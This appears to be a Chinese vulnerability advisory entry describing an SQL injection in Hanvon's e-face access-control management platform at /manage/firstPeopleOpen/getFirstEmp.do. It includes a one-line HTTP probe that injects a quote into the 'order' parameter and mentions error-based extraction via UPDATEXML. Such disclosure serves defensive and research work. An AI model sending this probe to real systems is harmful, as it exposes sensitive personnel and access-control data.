---
title: 汉王e脸通综合管理平台 /manage/firstPeopleOpen/getFirstEmp.do SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 汉王
product: 汉王e脸通综合管理平台
published: '2026-04-30'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/cd6P2bCPjUGNWZfGPLETY5kSPkjmp7Wdj_fuod3Be6tdqsL9FMYY3jP6FasqhEQSiXXUlaBb6r4PVMcg9KV1rz_x5TbXodhxwa0Ih5iYR7950vFiaOZ5dxrQW0VRJbHOcRmFNbjeJ8tnxh0lVCXvhAhq
references:
- https://mrxn.net/jswz/hanvon-efacego-getFirstEmp-sqli.html
- https://www.gm7.org/archives/26990
- https://ddpoc.com/DVB-2025-9680.html
- https://www.wlaqsys.com/archives/11641
- https://cn-sec.com/archives/tag/%E6%B1%89%E7%8E%8Be%E8%84%B8
- https://github.com/mr-xn/penetration_testing_poc
- https://mrxn.net/tag/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/page/14
- https://security.zone.ci/e/tags/?tagname=%E6%B1%89%E7%8E%8Be%E8%84%B8%E9%80%9A
- https://www.wlaqsys.com/archives/author/wlacs/page/20
- https://cn-sec.com/archives/tag/getfirstemp-do
---

# 汉王e脸通综合管理平台 /manage/firstPeopleOpen/getFirstEmp.do SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cd6P2bCPjUGNWZfGPLETY5kSPkjmp7Wdj_fuod3Be6tdqsL9FMYY3jP6FasqhEQSiXXUlaBb6r4PVMcg9KV1rz_x5TbXodhxwa0Ih5iYR7950vFiaOZ5dxrQW0VRJbHOcRmFNbjeJ8tnxh0lVCXvhAhq) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：汉王e脸通综合管理平台
- **收录日期**：2026-04-30
- **PoC 状态**：Public

## 描述

汉王e脸通综合管理平台是汉王科技推出的一款基于人脸识别技术的智能门禁管理平台，广泛应用于企业、学校、医院、政府等场景的出入口管理和考勤管理。该平台提供人员管理、门禁控制、访客管理、考勤统计、权限控制等核心功能，支持人脸识别、身份证验证、二维码验证等多种验证方式。汉王e脸通综合管理平台的 /manage/firstPeopleOpen/getFirstEmp.do 接口存在SQL注入漏洞，攻击者可通过order参数构造恶意的SQL语句，利用UPDATEXML函数进行基于错误的SQL注入，获取数据库敏感信息。

## PoC

```http
GET /manage/firstPeopleOpen/getFirstEmp.do?recoToken=ZuZBOrvLG8M&page=1&pageSize=10&groupId=1&order=' HTTP/1.1
```

独立文件：[`pocs/2026/2026_汉王e脸通综合管理平台-manage-firstpeopleopen-getfirstemp-do-sql-注入漏洞.http`](../../pocs/2026/2026_汉王e脸通综合管理平台-manage-firstpeopleopen-getfirstemp-do-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://mrxn.net/jswz/hanvon-efacego-getFirstEmp-sqli.html
- https://www.gm7.org/archives/26990
- https://ddpoc.com/DVB-2025-9680.html
- https://www.wlaqsys.com/archives/11641
- https://cn-sec.com/archives/tag/%E6%B1%89%E7%8E%8Be%E8%84%B8
- https://github.com/mr-xn/penetration_testing_poc
- https://mrxn.net/tag/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/page/14
- https://security.zone.ci/e/tags/?tagname=%E6%B1%89%E7%8E%8Be%E8%84%B8%E9%80%9A
- https://www.wlaqsys.com/archives/author/wlacs/page/20
- https://cn-sec.com/archives/tag/getfirstemp-do
